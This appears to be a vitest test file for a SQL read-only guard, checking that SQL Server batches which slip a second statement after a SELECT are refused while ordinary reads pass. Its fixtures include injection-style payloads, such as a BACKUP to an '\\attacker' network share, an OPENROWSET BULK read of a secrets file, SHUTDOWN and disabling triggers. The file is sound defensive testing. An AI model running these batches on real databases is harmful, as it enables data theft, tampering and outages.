// SQL Server runs a second statement written after a query, with or without a
// semicolon, and the warehouse guard now refuses one.
//
// THE REPORT. The driver sends a query's text as one batch (tedious's
// execSql), and T-SQL needs no `;` between statements. The guard looked for a
// `;` and for the statements every dialect shares, so these were read-only
// queries to it: SHUTDOWN, KILL, BACKUP to a network share, DISABLE TRIGGER,
// DBCC CHECKIDENT, WRITETEXT, DENY, RECEIVE. Each word it now refuses is
// reserved in T-SQL (no query can use it as a bare name) or is matched as a
// phrase, so the reads below still pass.
import { describe, expect, it } from "vitest";

import { checkWarehouseReadOnlySql } from "@/lib/sqlSafety";

const SQL_SERVER = ["sqlserver", "azure_synapse"];

const BATCHES: [string, string][] = [
  ["SHUTDOWN", "SELECT 1 SHUTDOWN WITH NOWAIT"],
  ["KILL", "SELECT 1 KILL 57"],
  ["BACKUP", "SELECT 1 BACKUP DATABASE sales TO DISK = '\\\\attacker\\share\\sales.bak'"],
  ["RESTORE", "SELECT 1 RESTORE DATABASE sales FROM DISK = 'C:\\old.bak'"],
  ["DISABLE TRIGGER", "SELECT 1 AS a DISABLE TRIGGER ALL ON dbo.orders"],
  ["ENABLE TRIGGER", "SELECT 1 AS a ENABLE TRIGGER ALL ON dbo.orders"],
  ["DBCC", "SELECT 1 DBCC CHECKIDENT ('dbo.orders', RESEED, 1)"],
  [
    "DECLARE",
    "SELECT 1 DECLARE @p varbinary(16) SELECT @p = TEXTPTR(notes) FROM dbo.orders WRITETEXT dbo.orders.notes @p 'changed'",
  ],
  ["DENY", "SELECT 1 DENY SELECT ON dbo.orders TO reporting"],
  ["RECEIVE", "SELECT 1 AS a RECEIVE TOP (100) * FROM dbo.OrderQueue"],
  ["SEND ON CONVERSATION", "SELECT 1 AS a SEND ON CONVERSATION @h (N'x')"],
  ["WAITFOR", "SELECT 1 WAITFOR DELAY '01:00:00'"],
  ["BEGIN", "SELECT 1 BEGIN TRANSACTION"],
  ["COMMIT", "SELECT 1 COMMIT"],
  ["USE", "SELECT 1 USE master"],
  ["SET", "SELECT 1 SET IDENTITY_INSERT dbo.orders ON"],
  ["BULK", "SELECT * FROM OPENROWSET(BULK 'C:\\secrets.txt', SINGLE_CLOB) AS x"],
  ["RECONFIGURE", "SELECT 1 RECONFIGURE"],
];

describe("SQL Server: a statement after the query is refused, with or without ;", () => {
  for (const provider of SQL_SERVER) {
    for (const [word, sql] of BATCHES) {
      it(`${provider}: ${word}`, () => {
        const v = checkWarehouseReadOnlySql(sql, provider);
        expect(v.ok).toBe(false);
        expect(!v.ok && v.reason).toContain(`"${word}"`);
      });
    }
  }

  it("and when the provider is not named, since the text may go to SQL Server", () => {
    const v = checkWarehouseReadOnlySql("SELECT 1 SHUTDOWN WITH NOWAIT");
    expect(v.ok).toBe(false);
    expect(!v.ok && v.reason).toMatch(/"SHUTDOWN" when read as SQL Server/);
  });

  it("says how to keep a column of that name", () => {
    const v = checkWarehouseReadOnlySql("SELECT receive FROM dbo.mail", "sqlserver");
    expect(!v.ok && v.reason).toContain("[receive]");
  });
});

describe("SQL Server: reads keep working", () => {
  for (const sql of [
    "SELECT TOP 10 id, amount FROM dbo.orders WITH (NOLOCK) ORDER BY id DESC",
    "SELECT id FROM dbo.orders ORDER BY id OFFSET 10 ROWS FETCH NEXT 5 ROWS ONLY",
    "SELECT [open], [close], [set] FROM dbo.prices",
    'SELECT "open", "close" FROM dbo.prices',
    "SELECT CASE WHEN amount > 1 THEN 'big' ELSE 'small' END AS size FROM dbo.orders",
    "SELECT IIF(amount > 1, 1, 0) AS big FROM dbo.orders",
    "SELECT disable, send, move FROM dbo.flags",
    "SELECT note FROM dbo.orders WHERE note = 'please backup and kill the batch'",
    "SELECT id FROM dbo.orders OPTION (USE HINT ('ENABLE_PARALLEL_PLAN_PREFERENCE'))",
    "WITH t AS (SELECT id FROM dbo.orders) SELECT count(*) FROM t",
  ]) {
    it(sql, () => {
      for (const provider of SQL_SERVER) {
        expect(checkWarehouseReadOnlySql(sql, provider), provider).toMatchObject({ ok: true });
      }
    });
  }
});

describe("other engines are not read as SQL Server", () => {
  it("PostgreSQL columns called open and close, and MySQL's IF()", () => {
    expect(checkWarehouseReadOnlySql("SELECT open, close FROM prices", "postgres").ok).toBe(true);
    expect(checkWarehouseReadOnlySql("SELECT IF(a > 1, 'x', 'y') FROM t", "mysql").ok).toBe(true);
    expect(checkWarehouseReadOnlySql("SELECT IF(a > 1, 'x', 'y') FROM t", "bigquery").ok).toBe(
      true,
    );
  });
});
